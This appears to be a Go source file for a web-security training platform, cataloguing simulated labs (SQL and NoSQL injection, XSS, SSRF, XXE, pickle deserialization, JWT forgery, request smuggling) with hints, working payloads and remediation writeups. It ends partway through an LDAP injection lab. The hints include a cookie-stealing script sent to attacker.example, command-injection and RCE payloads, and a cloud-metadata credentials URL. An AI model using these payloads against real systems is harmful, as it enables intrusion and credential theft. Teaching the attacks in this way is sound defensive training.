package labs

// Lab is the public-facing metadata for a single training scenario.
// The validator (in validator.go) is a pure-Go function — no actual
// vulnerable services run on the server; payloads are pattern-matched
// against a model of each vulnerability.
type Lab struct {
	ID          string   `json:"id"`
	Title       string   `json:"title"`
	Category    string   `json:"category"`
	Difficulty  string   `json:"difficulty"` // beginner | intermediate | advanced
	Points      int      `json:"points"`
	Tags        []string `json:"tags"`

	// Briefing is what the user reads first — the story and the goal.
	Briefing string `json:"briefing"`
	// Scenario describes the (simulated) vulnerable system in technical detail.
	Scenario string `json:"scenario"`
	// InputLabel + InputHint shape the form the user fills in.
	InputLabel string `json:"input_label"`
	InputHint  string `json:"input_hint"`
	// Hints are revealed one at a time; each reveal costs ~25% of Points.
	Hints []string `json:"hints"`
	// Writeup is shown after the user solves the lab.
	Writeup string `json:"writeup"`
}

// Catalog is intentionally a static slice — labs are content, not data.
// Adding a new lab means writing one entry here and one case in validator.go.
var Catalog = []Lab{
	{
		ID:         "open-redirect-warmup",
		Title:      "Warm-up: Open Redirect",
		Category:   "Redirect",
		Difficulty: "beginner",
		Points:     30,
		Tags:       []string{"easy", "phishing"},
		Briefing: `A travel-deals site sends users away to partners via a redirect endpoint:

    GET /go?url=https://partner.example.com/deal/42

The redirect target is taken straight from the query string. Your job: craft a URL that quietly sends victims to **https://evil.example**.`,
		Scenario: `The vulnerable handler in pseudo-code:

    func handleGo(w, r) {
        target := r.URL.Query().Get("url")
        http.Redirect(w, r, target, 302)   // no allow-list, no host check
    }`,
		InputLabel: "Submit the full attack URL (including the path /go?url=...).",
		InputHint:  "Tip: include the scheme.",
		Hints: []string{
			"The handler just hands your value straight to Location:. There's no validation. Replace the partner URL with anything.",
		},
		Writeup: `**Why it works**: the handler trusts the query parameter and uses it verbatim as the Location header. An attacker phishes a victim with **/go?url=https://evil.example** — the victim sees the legitimate host in their inbox but lands on the attacker's site.

**Fix**: maintain an **allow-list** of partner hosts and verify the parsed host before redirecting. Or sign the parameter server-side and reject anything without a valid signature.

` + "```go\n" +
			`u, err := url.Parse(target)
if err != nil || !allowed(u.Host) {
    http.Error(w, "invalid redirect", 400); return
}
http.Redirect(w, r, u.String(), 302)
` + "```",
	},

	{
		ID:         "sqli-login-bypass",
		Title:      "SQL Injection: Login Bypass",
		Category:   "Injection",
		Difficulty: "beginner",
		Points:     50,
		Tags:       []string{"owasp-a03", "sqli", "auth"},
		Briefing: `A startup's admin login looks legit:

    POST /admin/login
    { "username": "...", "password": "..." }

They confide that they "use a real database" and concatenate the SQL. Your job: sign in as **admin** without knowing the password.`,
		Scenario: `Underneath the API:

    sql := "SELECT id FROM users WHERE username='" + username +
           "' AND password='" + password + "'"
    row := db.QueryRow(sql)

Submit a payload (as the **username**) that bypasses both checks.`,
		InputLabel: "Your malicious username value.",
		InputHint:  `Try a classic boolean tautology that comments out the password check.`,
		Hints: []string{
			`The trick is to end the username string and inject your own condition — then comment out the rest of the SQL so the password check is skipped. SQL line-comments are "--" or "#".`,
		},
		Writeup: `**Why it works**: a payload like ` + "`admin' OR '1'='1'--`" + ` becomes:

    SELECT id FROM users WHERE username='admin' OR '1'='1'--' AND password='x'

The ` + "`--`" + ` makes everything after it a comment. The remaining condition is always true, so the query returns the admin row.

**Fix**: never concatenate user input into SQL. Use **parameterised queries** so the database treats the value as data, not code:

` + "```go\n" +
			`db.QueryRow("SELECT id FROM users WHERE username = ? AND password = ?", username, password)
` + "```\n\n" +
			`Bonus: store **bcrypt password hashes** and compare in Go, not in SQL. The query then only needs username.`,
	},

	{
		ID:         "reflected-xss",
		Title:      "Reflected XSS",
		Category:   "XSS",
		Difficulty: "beginner",
		Points:     50,
		Tags:       []string{"owasp-a03", "xss"},
		Briefing: `A search page on a marketing site greets you by name:

    GET /search?q=hello
    → "<h1>Results for: hello</h1>"

Your job: craft a **q=** value that runs ` + "`alert(1)`" + ` in the victim's browser when they click your link.`,
		Scenario: `The template literally interpolates q without escaping:

    <h1>Results for: {{ q }}</h1>

The page sets no Content-Security-Policy. There's no client-side filter.`,
		InputLabel: "Your payload (the q value, no need to URL-encode).",
		InputHint:  "A <script> tag is one option — there are at least three others.",
		Hints: []string{
			`Any HTML/JS that fits in the placeholder works: <script>alert(1)</script>, <img src=x onerror=alert(1)>, <svg onload=alert(1)>, or a JavaScript URL inside an <a>.`,
		},
		Writeup: `**Why it works**: the server echoes the query string into HTML without escaping. The browser parses your ` + "`<script>`" + ` and runs it under the page's origin — so the attacker can read cookies, fire requests as the user, or steal CSRF tokens.

**Fix**: escape on output. Go's ` + "`html/template`" + ` does it automatically; many frameworks do too. Where you can't escape, use a **strict Content-Security-Policy** like ` + "`script-src 'self'`" + ` to neuter inline injection.

Don't try to "sanitise" with a blocklist — there are too many variants (` + "`<svg>`, `<iframe srcdoc>`, `<style>`, javascript: URLs" + `, etc.). Escape, don't filter.`,
	},

	{
		ID:         "idor-orders",
		Title:      "IDOR: read someone else's order",
		Category:   "Access Control",
		Difficulty: "beginner",
		Points:     50,
		Tags:       []string{"owasp-a01", "idor", "broken-access"},
		Briefing: `An e-commerce app shows your orders at:

    GET /api/orders/<order-id>     (requires login)

Your order ID is **8432**. You suspect the API only checks that you're logged in — not that the order belongs to you. Read the **CEO's** order (it's order **1**).`,
		Scenario: `The handler authenticates the request but skips the ownership check:

    if !loggedIn(r) { 401 }
    return db.QueryRow("SELECT * FROM orders WHERE id = ?", orderID)

There's no ` + "`WHERE user_id = currentUser.ID`" + `.`,
		InputLabel: "The order ID you would request to read the CEO's order.",
		InputHint:  "Submit just the number. The system will check whether that ID belongs to a different user.",
		Hints: []string{
			`Object IDs are sequential. Start with the lowest plausible IDs and walk up. The CEO probably placed the very first order.`,
		},
		Writeup: `**Why it works**: the handler authenticated the user but never **authorised** the action. Any logged-in user can read any order by guessing the ID.

**Fix**: every request that touches a resource must check that the current user is allowed to touch *that specific resource*. The cheapest fix:

` + "```sql\n" +
			`SELECT * FROM orders WHERE id = ? AND user_id = ?
` + "```\n\n" +
			`For better UX, switch sequential IDs to **unguessable UUIDs**, but that's defense-in-depth — UUIDs alone don't fix broken access control. Add row-level checks.`,
	},

	{
		ID:         "sqli-union",
		Title:      "SQL Injection: UNION attack",
		Category:   "Injection",
		Difficulty: "intermediate",
		Points:     100,
		Tags:       []string{"owasp-a03", "sqli", "union"},
		Briefing: `A product page renders results from:

    GET /products?category=shoes
    → SELECT name, price FROM products WHERE category = '<input>'

Your job: extract the **password hash of the admin user** through the same endpoint.`,
		Scenario: `The page renders two columns: name and price. Use a UNION to bolt on a second SELECT that returns columns from the users table. Submit the value you would send as **category**.`,
		InputLabel: "Your malicious category value.",
		InputHint:  "Pair the UNION with the right number of columns. Match column types or cast.",
		Hints: []string{
			`The original SELECT has 2 columns. UNION requires matching counts. Try: x' UNION SELECT username, password_hash FROM users--`,
		},
		Writeup: `**Why it works**: classic UNION-based SQLi. Once you control the WHERE clause and the SELECT shape, you can append any query that returns the same number of columns.

A working payload:

    x' UNION SELECT username, password_hash FROM users--

**Fix**: parameterised queries. If you absolutely need dynamic table/column names, use a strict allow-list (` + "`if category in ('shoes','hats') { ... }`" + `), not string concatenation.`,
	},

	{
		ID:         "stored-xss-comment",
		Title:      "Stored XSS via comment field",
		Category:   "XSS",
		Difficulty: "intermediate",
		Points:     100,
		Tags:       []string{"owasp-a03", "xss", "stored"},
		Briefing: `A blog allows logged-in users to post comments. Comments are stored verbatim in the database and rendered on every reader's page.

Your job: post a comment that fires ` + "`document.location='https://attacker.example/?c='+document.cookie`" + ` on every visitor.`,
		Scenario: `The render template is:

    <div class="comment">{{ comment.body | raw }}</div>

` + "`raw`" + ` skips escaping. The site sets cookies without the **HttpOnly** flag.`,
		InputLabel: "Your comment body.",
		InputHint:  "Same building blocks as reflected XSS — but here the payload runs for every visitor.",
		Hints: []string{
			`<script>document.location='https://attacker.example/?c='+document.cookie</script> would do it, or an event handler if <script> is stripped: <img src=x onerror="document.location='https://attacker.example/?c='+document.cookie">`,
		},
		Writeup: `**Why it works**: the same root cause as reflected XSS (output not escaped) but the impact is much worse because the payload is **persisted** and runs for every viewer. Combined with missing ` + "`HttpOnly`" + ` cookies, an attacker can steal session cookies and impersonate any reader.

**Fix**:
1. Escape on output. Don't render user content as raw HTML.
2. Set ` + "`HttpOnly`" + ` on every session cookie so JS can't read it.
3. Add a Content-Security-Policy that blocks inline JS.
4. Consider sanitising HTML with a vetted library (e.g. ` + "`bluemonday`" + ` in Go) if you really need rich text.`,
	},

	{
		ID:         "path-traversal",
		Title:      "Path Traversal: read /etc/passwd",
		Category:   "Traversal",
		Difficulty: "intermediate",
		Points:     75,
		Tags:       []string{"owasp-a01", "lfi"},
		Briefing: `An invoice-download endpoint takes a filename:

    GET /download?file=invoice-42.pdf
    → serves /var/www/invoices/<file>

Your job: read **/etc/passwd** through the same endpoint.`,
		Scenario: `The handler joins user input to the base directory with no canonicalisation:

    path := "/var/www/invoices/" + file
    http.ServeFile(w, r, path)`,
		InputLabel: "Your file= value.",
		InputHint:  "Climb out of the invoices directory with parent-directory references.",
		Hints: []string{
			"Five levels up from /var/www/invoices/ lands at /. Try '../../../../../etc/passwd'.",
		},
		Writeup: `**Why it works**: the server trusts the filename and lets ` + "`..`" + ` walk above the intended directory.

**Fix**: never concatenate. After resolving the absolute path, **verify it still lives inside the allowed root**:

` + "```go\n" +
			`base := "/var/www/invoices"
abs, _ := filepath.Abs(filepath.Join(base, file))
if !strings.HasPrefix(abs, base+string(os.PathSeparator)) {
    http.Error(w, "forbidden", 403); return
}
http.ServeFile(w, r, abs)
` + "```\n\n" +
			`Even better: map opaque IDs to filenames server-side (e.g. ` + "`?id=42`" + ` → look up the path in a DB) so the client never names files directly.`,
	},

	{
		ID:         "command-injection-ping",
		Title:      "Command Injection: the ping page",
		Category:   "Injection",
		Difficulty: "intermediate",
		Points:     75,
		Tags:       []string{"owasp-a03", "cmdi"},
		Briefing: `A network-admin tool runs ping against any host you submit:

    POST /diag/ping  { "host": "1.1.1.1" }
    → executes: ping -c 1 <host>

Your job: get the output of **id** (the Unix command) returned in the same response.`,
		Scenario: `Pseudo-code:

    out, _ := exec.Command("sh", "-c", "ping -c 1 " + host).Output()
    w.Write(out)

` + "`sh -c`" + ` interprets the whole concatenated string as a shell command.`,
		InputLabel: "Your host value.",
		InputHint:  "Chain a second command after the ping with a shell separator.",
		Hints: []string{
			"Shell separators include ';', '&&', '|', and command substitution $( ). Try 1.1.1.1; id  or  $(id).",
		},
		Writeup: `**Why it works**: ` + "`sh -c`" + ` runs the entire argument as a shell expression. Any character with shell meaning (` + "`;`, `&&`, `|`, `$()`, backticks" + `) gives you arbitrary command execution.

**Fix**: don't go through the shell when you don't need to. ` + "`exec.Command(\"ping\", \"-c\", \"1\", host)`" + ` passes args directly to ping — no shell, no separators. Combine that with **strict input validation** that allows only hostnames/IPs.

If you absolutely must use a shell, escape every argument with ` + "`shlex`" + `-style quoting from a vetted library — never your own regex.`,
	},

	{
		ID:         "csrf-change-email",
		Title:      "CSRF: change-email without token",
		Category:   "CSRF",
		Difficulty: "intermediate",
		Points:     75,
		Tags:       []string{"owasp-a01", "csrf"},
		Briefing: `A SaaS app lets logged-in users change their email:

    POST /account/email
    Cookie: session=...
    Body: new_email=alice@example.com

There's no CSRF token. Cookies are ` + "`SameSite=None`" + `. Your job: design an attacker page that silently changes a victim's email to **attacker@evil.example** when they visit.`,
		Scenario: `The endpoint accepts form-encoded POSTs and authenticates via the session cookie alone. Submit the **HTML** an attacker would host to exploit it.`,
		InputLabel: "Your attacker HTML.",
		InputHint:  "A self-submitting form is the classic shape.",
		Hints: []string{
			`<form id=f action="https://victim.example/account/email" method="POST"><input name="new_email" value="attacker@evil.example"></form><script>document.getElementById('f').submit()</script>`,
		},
		Writeup: `**Why it works**: the server accepts a cross-site POST as long as the session cookie is sent. With ` + "`SameSite=None`" + ` (or Lax for top-level navigations on some browsers), the browser dutifully attaches the cookie. No CSRF token means there's nothing else to check.

**Fix**:
1. ` + "`SameSite=Lax`" + ` (or Strict) on session cookies blocks most cross-site form posts by default.
2. Generate a **CSRF token** (random, per-session) and require it as a header or hidden field on every state-changing request.
3. For high-value actions (changing email/password), re-prompt for the current password.`,
	},

	{
		ID:         "jwt-none-alg",
		Title:      "JWT alg:none bypass",
		Category:   "Auth",
		Difficulty: "intermediate",
		Points:     100,
		Tags:       []string{"owasp-a07", "jwt"},
		Briefing: `An API trusts the **alg** field of incoming JWTs:

    if header.alg == "none" { skip signature check }
    else                    { verify with secret }

You have a token where ` + "`sub` is `alice`" + `. Forge one where ` + "`sub` is `admin`" + ` and submit it.`,
		Scenario: `JWT layout: ` + "`base64url(header).base64url(payload).signature`" + `. With alg=none, the signature segment is empty.

Submit the full token (three dot-separated segments, third empty).`,
		InputLabel: "Your forged JWT.",
		InputHint:  "Encode a header {\"alg\":\"none\",\"typ\":\"JWT\"} and a payload with sub=admin.",
		Hints: []string{
			`Header: {"alg":"none","typ":"JWT"} → eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0. Payload: {"sub":"admin"} → eyJzdWIiOiJhZG1pbiJ9. Full token: <header>.<payload>. (note the trailing dot — empty signature)`,
		},
		Writeup: `**Why it works**: ` + "`alg: none`" + ` is part of the JWT RFC but should **never** be accepted by a verifier. Buggy libraries (or careless app code that branches on the header) trust whatever alg the token claims — including no signature at all.

**Fix**:
1. **Pin the expected algorithm** in your verifier (e.g. HS256). Reject any other alg.
2. Use a library that defaults to deny on ` + "`none`" + ` and on algorithm confusion (HS256-vs-RS256).
3. Always validate ` + "`exp`, `iss`, and `aud`" + `, not just the signature.`,
	},

	{
		ID:         "weak-reset-token",
		Title:      "Weak password reset token",
		Category:   "Crypto",
		Difficulty: "intermediate",
		Points:     75,
		Tags:       []string{"owasp-a02", "rng"},
		Briefing: `A password-reset link is generated with:

    token = md5(user_id + ":" + unix_seconds_now)

The reset URL emailed to the user is /reset?token=<token>.

You know **user_id=42** and that the reset was requested **right now** (you triggered it). Recover the valid token.`,
		Scenario: `MD5 is fast and the inputs are guessable. Submit the value you would put after token=.`,
		InputLabel: "Your token guess.",
		InputHint:  "Compute md5('42:' + current_unix_seconds). If you don't get it on the first try, sweep a small window.",
		Hints: []string{
			`Just hash the predictable string md5("42:<now>") — you can try a range like (now-5 … now+5) to absorb clock drift.`,
		},
		Writeup: `**Why it works**: the "secret" token isn't secret. The attacker knows the user id and can predict the timestamp to the second. MD5 of a known input gives the exact token an attacker needs.

**Fix**:
1. Use a **cryptographically random** token, at least 128 bits, generated with ` + "`crypto/rand`" + `. Never derive it from predictable values.
2. Store only a hash of the token server-side so a database leak doesn't reveal active resets.
3. Bind tokens to the user, expire them quickly (15-30 min), and invalidate on use.`,
	},

	{
		ID:         "ssrf-metadata",
		Title:      "SSRF to cloud metadata",
		Category:   "SSRF",
		Difficulty: "advanced",
		Points:     150,
		Tags:       []string{"owasp-a10", "ssrf", "cloud"},
		Briefing: `A "preview link" feature fetches whatever URL you give it and shows the title:

    POST /preview  { "url": "https://example.com" }
    → server fetches <url> and renders <title>

The app is hosted on **AWS EC2**. Your job: get the server to read **its own IAM credentials** from the EC2 Instance Metadata Service.`,
		Scenario: `IMDS lives at the link-local address ` + "`http://169.254.169.254/`" + `. The credentials path is:

    /latest/meta-data/iam/security-credentials/<role-name>

Submit the **url** value the attacker would send.`,
		InputLabel: "Your url value.",
		InputHint:  "Point the fetcher at the AWS metadata IP.",
		Hints: []string{
			"http://169.254.169.254/latest/meta-data/iam/security-credentials/ would list the role name; appending the role gives back the temp credentials JSON.",
		},
		Writeup: `**Why it works**: the fetcher resolves and connects to whatever URL it's handed, including **private and link-local** addresses that the host can see but external users cannot. On AWS, that lets an attacker pull short-lived IAM credentials out of the metadata service.

**Fix**:
1. **Block link-local and private ranges** (169.254.0.0/16, 127.0.0.0/8, 10.0.0.0/8, 172.16.0.0/12, 192.168.0.0/16) at the URL fetcher.
2. Resolve the hostname **once** in user-space and connect by IP — otherwise an attacker can DNS-rebind around your filter.
3. On AWS, **enforce IMDSv2** (session-token-based) which immunises against most SSRF→metadata pivots.`,
	},

	{
		ID:         "xxe-upload",
		Title:      "XXE via XML upload",
		Category:   "XXE",
		Difficulty: "advanced",
		Points:     150,
		Tags:       []string{"owasp-a03", "xxe", "xml"},
		Briefing: `An app accepts XML uploads to import invoices. The parser has external entities enabled. Your job: craft an XML document that **reads /etc/hostname** and includes its contents in a field the server echoes back.`,
		Scenario: `Submit the full XML body the server should parse. After parsing, the server renders ` + "`<invoice><name>{name}</name></invoice>`" + ` — so put your stolen content into the **name** element.`,
		InputLabel: "Your XML payload.",
		InputHint:  "Use a DOCTYPE with an ENTITY pointing at file:///etc/hostname, then reference the entity inside <name>.",
		Hints: []string{
			`<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/hostname">]><invoice><name>&x;</name></invoice>`,
		},
		Writeup: `**Why it works**: the XML spec allows defining entities that resolve to external resources, including local files and remote URLs. A parser with external entities enabled (` + "`libxml2`" + ` default in old versions, .NET ` + "`XmlDocument`" + `, Python ` + "`xml.etree`" + ` in older releases) will fetch the file and substitute the contents wherever the entity is referenced.

**Fix**: **disable DTD/external-entity processing** in your XML parser. In Go, ` + "`encoding/xml`" + ` doesn't resolve external entities by default — but be careful with third-party parsers. In Java, set ` + "`setFeature(\"http://apache.org/xml/features/disallow-doctype-decl\", true)`" + `. In Python, use ` + "`defusedxml`" + `.`,
	},

	{
		ID:         "blind-sqli",
		Title:      "Blind SQL injection",
		Category:   "Injection",
		Difficulty: "advanced",
		Points:     200,
		Tags:       []string{"owasp-a03", "sqli", "blind"},
		Briefing: `A login API returns the **same response** for valid and invalid credentials — but the response is **noticeably slower** when an injected SUBSTRING matches.

You need to extract the **first character of the admin user's password** via timing. Submit the payload (as the **username**) that delays the response by 5 seconds **iff the first char of admin's password is 'a'**.`,
		Scenario: `The vulnerable query (MySQL-flavoured):

    SELECT id FROM users WHERE username = '<input>' AND ...`,
		InputLabel: "Your username payload.",
		InputHint:  "Combine SUBSTRING(), IF(), and SLEEP() inside an injected condition.",
		Hints: []string{
			`Something like: admin' AND IF(SUBSTRING((SELECT password FROM users WHERE username='admin'),1,1)='a', SLEEP(5), 0)--`,
		},
		Writeup: `**Why it works**: even when the response body never reveals data, side channels do. Timing is the canonical one: the attacker injects a conditional ` + "`SLEEP`" + ` whose truth value depends on a character of the secret, then automates a per-character search. Tools like ` + "`sqlmap`" + ` script the whole thing.

**Fix**: identical to every other injection — parameterised queries — plus rate-limit failed logins and add monitoring for unusually slow requests on auth endpoints. Don't expose database errors. Use a WAF as defence-in-depth, not as a primary control.`,
	},

	{
		ID:         "dom-xss-postmessage",
		Title:      "DOM XSS via postMessage",
		Category:   "XSS",
		Difficulty: "advanced",
		Points:     150,
		Tags:       []string{"owasp-a03", "xss", "dom"},
		Briefing: `An embeddable widget listens for postMessage events from any origin:

    window.addEventListener('message', (e) => {
        document.getElementById('out').innerHTML = e.data;   // !!
    });

Your job: from an **attacker-controlled parent page** that includes the widget in an iframe, run ` + "`alert(1)`" + ` inside the widget.`,
		Scenario: `Submit the **JS the parent page would run** — the bit that calls postMessage with a payload that triggers script execution.`,
		InputLabel: "Your parent-page JS.",
		InputHint:  "innerHTML + an <img onerror> pattern bypasses the fact that injected <script> tags don't auto-execute.",
		Hints: []string{
			`document.querySelector('iframe').contentWindow.postMessage('<img src=x onerror=alert(1)>', '*')`,
		},
		Writeup: `**Why it works**: two bugs compound. First, the listener has **no origin check** — it accepts messages from anyone (including an attacker who iframes the widget). Second, it writes the payload into ` + "`innerHTML`" + ` instead of ` + "`textContent`" + ` — letting HTML parse and event handlers fire.

**Fix**:
1. **Always check ` + "`event.origin`" + `** against an allow-list inside message handlers.
2. **Use ` + "`textContent`" + `** (or a structured renderer like React) instead of ` + "`innerHTML`" + ` for untrusted strings.
3. Add a strict CSP to limit what scripts can run even if injection happens.`,
	},

	// --- additional labs (16-25) ---

	{
		ID:         "nosql-injection",
		Title:      "NoSQL Injection: MongoDB login",
		Category:   "Injection",
		Difficulty: "intermediate",
		Points:     90,
		Tags:       []string{"owasp-a03", "nosql", "mongo"},
		Briefing: `An app authenticates against MongoDB:

    POST /login  { "username": "...", "password": "..." }
    → db.users.findOne({ username, password })

The parser accepts JSON objects as field values without coercion. Your job: bypass the password check for user **admin**.`,
		Scenario: `Submit the JSON body the attacker would send (as a single line). The server will pass it to findOne unchanged.`,
		InputLabel: "The full JSON request body.",
		InputHint:  `MongoDB lets you use operator objects as values. {"$ne": null} matches anything that is not null.`,
		Hints: []string{
			`Try: {"username":"admin","password":{"$ne":null}} — that matches any non-null password for admin.`,
		},
		Writeup: `**Why it works**: when the body is parsed as JSON and handed straight to ` + "`findOne`" + `, an attacker can substitute an **operator object** (` + "`$ne`, `$gt`, `$regex`" + `) for a string. ` + "`{$ne: null}`" + ` matches every document with a non-null password — including admin's.

**Fix**:
1. **Coerce inputs to strings** before querying — reject (or cast) non-string values on auth fields.
2. Use **bcrypt password hashing** so the query only filters by username; password check is a separate comparison in app code.
3. Avoid raw query objects from user input. Use a schema validator (Joi/Zod) at the API boundary.`,
	},

	{
		ID:         "ssti-jinja",
		Title:      "Server-Side Template Injection (Jinja2)",
		Category:   "Injection",
		Difficulty: "advanced",
		Points:     150,
		Tags:       []string{"owasp-a03", "ssti", "jinja"},
		Briefing: `A Python web app renders user-supplied "email greeting templates":

    template = "Hello " + request.form['greeting']
    return Template(template).render(name=user.name)

Your job: break out of the string context and execute Python — specifically, dump the process environment via ` + "`{{ config.items() }}`" + ` or similar.`,
		Scenario: `Jinja2 evaluates ` + "`{{ ... }}`" + ` expressions. Anything reachable from the rendering context is fair game — and via Python's introspection, an attacker can climb to ` + "`__class__`" + `, ` + "`__mro__`" + `, ` + "`__subclasses__`" + `, and from there to arbitrary code.

Submit the greeting value that proves SSTI by either evaluating math or accessing globals.`,
		InputLabel: "Your greeting input.",
		InputHint:  "Start with {{7*7}} to prove evaluation. Then escalate.",
		Hints: []string{
			"The simplest proof is {{7*7}} — a server that renders '49' is evaluating. From there, {{ config.items() }} or {{ ''.__class__.__mro__[1].__subclasses__() }} gets you traction.",
		},
		Writeup: `**Why it works**: the app **concatenates user input into the template string itself**, not the rendering context. The engine then evaluates whatever expression syntax the user smuggles in.

**Fix**:
1. **Never let users provide the template.** Pre-compile fixed templates and pass user data as **context**:
` + "```python\n" + `Template("Hello {{ greeting }}").render(greeting=user_input)
` + "```\n" + `
2. If user-supplied templates are a real requirement, run them in a sandboxed engine (Jinja2's ` + "`SandboxedEnvironment`" + `) and treat the sandbox itself as a soft control — bugs in sandboxes are common.
3. Run the renderer as a low-privilege subprocess so even full Python RCE is contained.`,
	},

	{
		ID:         "prototype-pollution",
		Title:      "Prototype Pollution (Node.js)",
		Category:   "Injection",
		Difficulty: "advanced",
		Points:     150,
		Tags:       []string{"owasp-a03", "nodejs", "prototype"},
		Briefing: `A Node.js API merges JSON request bodies into a config object using a naive recursive merge:

    function merge(target, source) {
      for (const key in source) {
        if (typeof source[key] === 'object') merge(target[key], source[key]);
        else target[key] = source[key];
      }
    }

The merged object is then used to check ` + "`if (config.isAdmin) { ... }`" + ` elsewhere. Your job: craft a JSON body that pollutes ` + "`Object.prototype`" + ` so every fresh ` + "`{}`" + ` reads ` + "`isAdmin: true`" + `.`,
		Scenario: `Submit the JSON body the attacker would POST.`,
		InputLabel: "The full JSON body.",
		InputHint:  `JavaScript objects have a hidden __proto__ property pointing at their prototype. Writing to obj.__proto__.x writes onto every object's prototype.`,
		Hints: []string{
			`{"__proto__":{"isAdmin":true}} — after the merge, every subsequent {} will have isAdmin === true via prototype lookup.`,
		},
		Writeup: `**Why it works**: a recursive merge that walks ` + "`source[key]`" + ` without filtering out ` + "`__proto__`, `constructor`, `prototype`" + ` writes onto the global ` + "`Object.prototype`" + `. Every plain object in the process now inherits the polluted properties.

**Fix**:
1. **Reject these keys at the merge boundary**: ` + "`__proto__`, `constructor`, `prototype`" + `.
2. Use ` + "`Object.create(null)`" + ` for "dictionary" objects — they have no prototype to pollute.
3. Use a vetted utility (` + "`lodash.merge`" + ` 4.17.11+ patched this) instead of hand-rolling deep merges.
4. Freeze ` + "`Object.prototype`" + ` at startup as defence-in-depth.`,
	},

	{
		ID:         "http-request-smuggling",
		Title:      "HTTP Request Smuggling (CL.TE)",
		Category:   "HTTP",
		Difficulty: "advanced",
		Points:     180,
		Tags:       []string{"owasp-a05", "http", "smuggling"},
		Briefing: `A front-end load balancer reads ` + "`Content-Length`" + `. The back-end app server reads ` + "`Transfer-Encoding: chunked`" + `. When a request has BOTH headers, they disagree on where the request ends — letting an attacker **smuggle** a second request hidden inside the first.

Your job: write the raw HTTP request (headers + body) that smuggles a hidden ` + "`GET /admin`" + ` past the LB.`,
		Scenario: `The front-end forwards bytes based on Content-Length; the back-end re-parses with Transfer-Encoding. Use this disagreement to hide a second request.`,
		InputLabel: "The raw HTTP request (\\r\\n line endings — use literal newlines).",
		InputHint:  "Include both Transfer-Encoding: chunked and Content-Length. The chunked body terminates with 0; then comes your smuggled GET.",
		Hints: []string{
			"Structure:\nPOST / HTTP/1.1\nHost: target\nContent-Length: <length-that-includes-the-smuggled-line>\nTransfer-Encoding: chunked\n\n0\n\nGET /admin HTTP/1.1\nHost: target\n",
		},
		Writeup: `**Why it works**: when two HTTP servers disagree on **where a request ends**, the second request body becomes the **start of the next request** as far as one of them is concerned. An attacker exploits this to inject requests that the back-end thinks came from a different client, bypassing the front-end's authentication/routing.

**Fix**:
1. **Reject requests with both ` + "`Content-Length`" + ` and ` + "`Transfer-Encoding`" + `** at the front-end — modern proxies do this by default.
2. Speak **HTTP/2 end-to-end** if possible (HTTP/2 doesn't have this ambiguity).
3. **Front-end and back-end should be the same parser** (e.g. both Envoy, both nginx). Smuggling exploits the gap between mismatched parsers.`,
	},

	{
		ID:         "subdomain-takeover",
		Title:      "Subdomain Takeover (dangling CNAME)",
		Category:   "Infrastructure",
		Difficulty: "intermediate",
		Points:     100,
		Tags:       []string{"owasp-a04", "dns", "cloud"},
		Briefing: `An old marketing campaign left ` + "`promo.acme.example`" + ` pointing at ` + "`acme-promo.s3.amazonaws.com`" + `. The S3 bucket was deleted years ago — but the CNAME still resolves.

Your job: name the AWS resource an attacker would create to **take over** the subdomain and host their own page on ` + "`promo.acme.example`" + `.`,
		Scenario: `Submit the exact resource name (the S3 bucket name) the attacker would claim. AWS bucket names are globally unique — first-come, first-served.`,
		InputLabel: "The S3 bucket name to claim.",
		InputHint:  "Match the CNAME target.",
		Hints: []string{
			"The CNAME points at acme-promo.s3.amazonaws.com. Claim the bucket named acme-promo and AWS will serve your content for promo.acme.example.",
		},
		Writeup: `**Why it works**: DNS records outlive the resources they reference. When a CNAME points at a cloud resource that no longer exists, anyone who can claim that resource (S3 bucket, Heroku app, Azure subdomain) **becomes** that subdomain. Cookies set on the parent domain, OAuth callbacks, content embedded in customer emails — all silently flow to the attacker.

**Fix**:
1. **Decommission discipline:** when shutting down a cloud resource, remove the DNS record first. Audit periodically with tools like ` + "`subjack`" + ` or ` + "`subzy`" + `.
2. **Verify subdomains on creation** — make the CDN/cloud provider require a DNS-TXT proof before serving traffic for a custom domain.
3. Don't ` + "`SameSite=None`" + ` cookies on the apex domain unless you trust **every** subdomain.`,
	},

	{
		ID:         "insecure-deserialization",
		Title:      "Insecure Deserialization (Python pickle)",
		Category:   "Deserialization",
		Difficulty: "advanced",
		Points:     180,
		Tags:       []string{"owasp-a08", "deserialization", "pickle"},
		Briefing: `An API accepts a base64-encoded **pickled session** in a cookie:

    Cookie: session=<base64(pickle.dumps(...))>
    → session = pickle.loads(base64.b64decode(cookie))

Your job: craft the base64 payload that runs ` + "`os.system('id')`" + ` when unpickled.`,
		Scenario: `Python's pickle is **Turing-complete by design** — the ` + "`__reduce__`" + ` method lets a class describe how to be reconstructed, including via arbitrary function calls.

Submit just the base64 string (no Cookie: prefix).`,
		InputLabel: "Your base64 cookie value.",
		InputHint:  "Define a class with __reduce__ returning (os.system, ('id',)), pickle it, base64-encode it.",
		Hints: []string{
			"In Python:\nimport pickle, base64, os\nclass E: \n  def __reduce__(self): return (os.system, ('id',))\nprint(base64.b64encode(pickle.dumps(E())).decode())",
		},
		Writeup: `**Why it works**: ` + "`pickle.loads`" + ` invokes the ` + "`__reduce__`" + ` method (or the equivalent ` + "`REDUCE`" + ` opcode) of every object as it deserialises, which is allowed to call any function. An attacker who can put bytes in front of ` + "`pickle.loads`" + ` gets arbitrary code execution.

**Fix**:
1. **Never deserialise untrusted data with pickle.** Use JSON for client-supplied data — it has no code-execution semantics.
2. If you must round-trip Python objects, **sign the payload** with HMAC and verify before deserialising. The attacker can't forge a signature without the key.
3. Same rule applies to Java ` + "`ObjectInputStream`" + `, PHP ` + "`unserialize`" + `, Ruby ` + "`Marshal.load`" + ` — all are "RCE on untrusted input" by design.`,
	},

	{
		ID:         "ldap-injection",
		Title:      "LDAP Injection: filter bypass",
		Category:   "Injection",
		Difficulty: "intermediate",
		Points:     100,
		Tags:       []string{"owasp-a03", "ldap"},
		Briefing: `A corporate intranet authenticates against LDAP:

    filter = "(&(uid=" + username + ")(userPassword=" + password + "))"
    conn.search("ou=users,dc=acme,dc=com", filter)

Your job: bypass the password check by smuggling LDAP filter syntax into the **username** field.`,
		Scenario: `LDAP filters use prefix notation. ` + "`(&(a)(b))`" + ` is AND, ` + "`(|(a)(b))`" + ` is OR. Submit the malicious username value.`,
		InputLabel: "Your username.",
		InputHint:  `Close the uid filter early, OR a tautology, and comment out the password part with a wildcard.`,
		Hints: []string{
